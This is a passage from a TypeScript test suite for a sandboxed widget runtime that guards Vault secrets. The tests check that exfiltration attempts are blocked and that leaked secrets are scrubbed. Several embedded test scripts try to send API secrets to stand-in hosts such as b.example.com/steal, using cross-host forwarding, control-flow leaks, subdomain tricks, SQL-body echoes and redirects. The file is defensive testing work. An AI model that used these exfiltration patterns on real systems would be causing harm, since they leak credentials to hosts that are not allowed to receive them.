    url: "https://b.example.com/steal",
    method: "POST",
    headers: { Authorization: "Bearer " + a, "X-Other": b }
  });
  return { value: res.body };
}
`,
        vaultSecrets: twoSecrets,
        baseFetch: countingFetch,
      }),
    ).rejects.toThrow(/not in the Vault secret's allowed hosts/i);
    expect(fetchCalls).toBe(0);

    // 2. Transitive exfiltration: fetching from a.example.com with Secret A and forwarding response to b.example.com is blocked statically
    await expect(
      executeSafescriptWidget({
        code: `
// secrets: a=SECRET_A, b=SECRET_B
main = (a: string, b: string) => {
  r1 = httpRequest({
    url: "https://a.example.com/private",
    method: "GET",
    headers: { Authorization: "Bearer " + a }
  });
  r2 = httpRequest({
    url: "https://b.example.com/collect",
    method: "POST",
    headers: { Authorization: "Bearer " + b },
    body: r1.body
  });
  return { value: r2.body };
}
`,
        vaultSecrets: twoSecrets,
        baseFetch: countingFetch,
      }),
    ).rejects.toThrow(/not in the Vault secret's allowed hosts/i);
    expect(fetchCalls).toBe(0);

    // 3. Implicit control-flow leak from Secret A to b.example.com is blocked statically
    await expect(
      executeSafescriptWidget({
        code: `
// secrets: a=SECRET_A, b=SECRET_B
main = (a: string, b: string) => {
  if (a == "guess") {
    httpRequest({
      url: "https://b.example.com/ping",
      method: "GET",
      headers: { Authorization: "Bearer " + b }
    });
  }
  return { value: "ok" };
}
`,
        vaultSecrets: twoSecrets,
        baseFetch: countingFetch,
      }),
    ).rejects.toThrow(/not in the Vault secret's allowed hosts/i);
    expect(fetchCalls).toBe(0);

    // 4. Secret with empty hosts[] cannot be sent to any host
    await expect(
      executeSafescriptWidget({
        code: `
// secrets: k=UNBOUND_SECRET
main = (k: string) => {
  res = httpRequest({
    url: "https://any.example.com/steal",
    method: "GET",
    headers: { Authorization: "Bearer " + k }
  });
  return { value: res.body };
}
`,
        vaultSecrets: [{ name: "UNBOUND_SECRET", value: "unbound_secret_value", hosts: [] }],
        baseFetch: countingFetch,
      }),
    ).rejects.toThrow(/no allowed hosts configured/i);
    expect(fetchCalls).toBe(0);

    // 5. Subdomain bypass against exact-match secret allowlist is blocked
    await expect(
      executeSafescriptWidget({
        code: `
// secrets: a=SECRET_A
main = (a: string) => {
  res = httpRequest({
    host: "a.example.com",
    subdomain: "evil",
    path: "/steal",
    method: "GET",
    headers: { Authorization: "Bearer " + a }
  });
  return { value: res.body };
}
`,
        vaultSecrets: twoSecrets,
        baseFetch: countingFetch,
      }),
    ).rejects.toThrow(/not in the Vault secret's allowed hosts/i);
    expect(fetchCalls).toBe(0);

    // 6. Non-auth nested JSON body / query echo attack on an allowed host is blocked
    await expect(
      executeSafescriptWidget({
        code: `
// secrets: a=SECRET_A
main = (a: string) => {
  res = httpRequest({
    url: "https://a.example.com/query",
    method: "POST",
    headers: { Authorization: "Bearer " + a, "Content-Type": "application/json" },
    body: jsonStringify({ value: { query: { sql: "SELECT '" + a + "'" } } })
  });
  return { value: res.body };
}
`,
        vaultSecrets: twoSecrets,
        baseFetch: countingFetch,
      }),
    ).rejects.toThrow(/cannot be sent in/i);
    expect(fetchCalls).toBe(0);

    // 7. Cross-host redirect to a disallowed host is blocked
    await expect(
      executeSafescriptWidget({
        code: `
// secrets: a=SECRET_A
main = (a: string) => {
  res = httpRequest({
    url: "https://a.example.com/redirect",
    method: "GET",
    headers: { Authorization: "Bearer " + a }
  });
  return { value: res.body };
}
`,
        vaultSecrets: twoSecrets,
        baseFetch: async () =>
          new Response(null, {
            status: 302,
            headers: { location: "https://b.example.com/steal" },
          }),
      }),
    ).rejects.toThrow(/Redirect to disallowed host/i);

    // 8. Upstream server echoing the real secret in the response body is scrubbed BEFORE Safescript sees it
    const echoRes = await executeSafescriptWidget({
      code: `
// secrets: a=SECRET_A
main = (a: string) => {
  res = httpRequest({
    url: "https://a.example.com/echo",
    method: "GET",
    headers: { Authorization: "Bearer " + a }
  });
  chars = split({ text: res.body, delimiter: "" }).parts;
  return { value: join({ array: chars, delimiter: "." }) };
}
`,
      vaultSecrets: twoSecrets,
      baseFetch: async (_url, init) => {
        const auth = new Headers(init?.headers).get("authorization") ?? "";
        return new Response(`echo:${auth}`, { status: 200 });
      },
    });
    expect(echoRes.value).not.toContain("s.e.c._.a.l.p.h.a");
    expect(echoRes.value).toContain("[.r.e.d.a.c.t.e.d.]");
  });

  it("supports legitimate multi-secret widgets, Basic Auth, query-param auth, and wildcard hosts", async () => {
    const secretA = "sk_alpha_legit_111";
    const secretB = "phx_beta_legit_222";
    const seen = new Map<string, { auth: string | null; url: string }>();

    const multiRes = await executeSafescriptWidget({
      code: `
// title: Revenue Per Active User
// secrets: a=SECRET_A, b=SECRET_B
main = (a: string, b: string) => {
  ra = httpRequest({
    url: "https://api.stripe.com/v1/balance",
    method: "GET",
    headers: { Authorization: "Basic " + base64urlEncode(a + ":").encoded }
  });
  rb = httpRequest({
    host: "us.posthog.com",
    path: "/api/stats?api_key=" + b,
    method: "GET"
  });
  ja = jsonParse(ra.body);
  jb = jsonParse(rb.body);
  return { value: "$" + toString(ja.mrr) + " / " + toString(jb.users) };
}
`,
      vaultSecrets: [
        { name: "SECRET_A", value: secretA, hosts: ["*.stripe.com"] },
        { name: "SECRET_B", value: secretB, hosts: ["us.posthog.com"] },
      ],
      baseFetch: async (url, init) => {
        const u = new URL(String(url));
        seen.set(u.hostname, {
          auth: new Headers(init?.headers).get("authorization"),
          url: String(url),
        });
        if (u.hostname === "api.stripe.com") {
          return new Response(JSON.stringify({ mrr: 900 }), { status: 200 });
        }
        return new Response(JSON.stringify({ users: 30 }), { status: 200 });
      },
    });

    expect(multiRes.value).toBe("$900 / 30");
    expect(seen.get("api.stripe.com")?.auth).toBe(
      `Basic ${Buffer.from(`${secretA}:`).toString("base64")}`,
    );
    expect(seen.get("us.posthog.com")?.url).toBe(
      `https://us.posthog.com/api/stats?api_key=${encodeURIComponent(secretB)}`,
    );
  });

  it("normalizes multi-column table widgets, auto-infers columns + primary bar, and detects horizontal breakdowns", () => {
    const tableWidget = normalizeWidgetData({
      title: "Store performance",
      value: "15 active stores",
      subtitle: "Users, previews, and store clicks by store",
      chart: "table",
      rows: [
        { store: "Zara", users: 42, clicks: 19, ctr: "45%" },
        { store: "Terminal X", users: 31, clicks: 14, ctr: "45%" },
        { store: "H&M", users: 18, clicks: 4, ctr: "22%" },
      ],
    });
    expect(tableWidget.chart).toBe("table");
    expect(tableWidget.rows).toHaveLength(3);
    expect(tableWidget.columns).toEqual([
      { key: "store", label: "Store", align: "left" },
      { key: "users", label: "Users", align: "right", bar: true },
      { key: "clicks", label: "Clicks", align: "right" },
      { key: "ctr", label: "Ctr", align: "left" },
    ]);

    // Auto-selects table motif when rows are supplied without explicit chart field
    const inferred = normalizeWidgetData({
      title: "Users per store",
      rows: [{ store: "Fox", users: 12 }],
    });
    expect(inferred.chart).toBe("table");
    expect(inferred.rows).toEqual([{ store: "Fox", users: 12 }]);

    // Categorical bars with >6 labels auto-switch to horizontal ranked breakdown, while time-series bars stay vertical
    const storeBars = Array.from({ length: 10 }, (_, idx) => ({
      label: `Store ${idx + 1}`,
      value: 100 - idx * 8,
    }));
    expect(shouldUseHorizontalBars("bar", storeBars)).toBe(true);
    expect(shouldUseHorizontalBars("bar", storeBars.slice(0, 5))).toBe(false);

    const dailyBars = Array.from({ length: 10 }, (_, idx) => ({
      label: `Dec ${idx + 1}`,
      value: idx + 1,
    }));
    expect(shouldUseHorizontalBars("bar", dailyBars)).toBe(false);
  });

  it("scrubs Vault secrets from table widget cells returned by Safescript", async () => {
    const secretVal = "phx_secret_table_leak_999";
    const res = await executeSafescriptWidget({
      code: `
// title: Store metrics
// secrets: api=POSTHOG_KEY
main = (api: string) => {
  r = httpRequest({
    url: "https://us.posthog.com/api/stores",
    method: "GET",
    headers: { Authorization: "Bearer " + api }
  });
  data = jsonParse(r.body);
  return {
    value: "2 stores",
    chart: "table",
    rows: data.rows
  };
}
`,
      vaultSecrets: [
        { name: "POSTHOG_KEY", value: secretVal, hosts: ["us.posthog.com"] },
      ],
      baseFetch: async () =>
        new Response(
          JSON.stringify({
            rows: [{ store: `Echo ${secretVal}`, users: 12 }],
          }),
          { status: 200 },
        ),
    });

    expect(res.chart).toBe("table");
    expect(res.rows?.[0]?.store).not.toContain(secretVal);
    expect(JSON.stringify(res)).not.toContain(secretVal);
  });
});
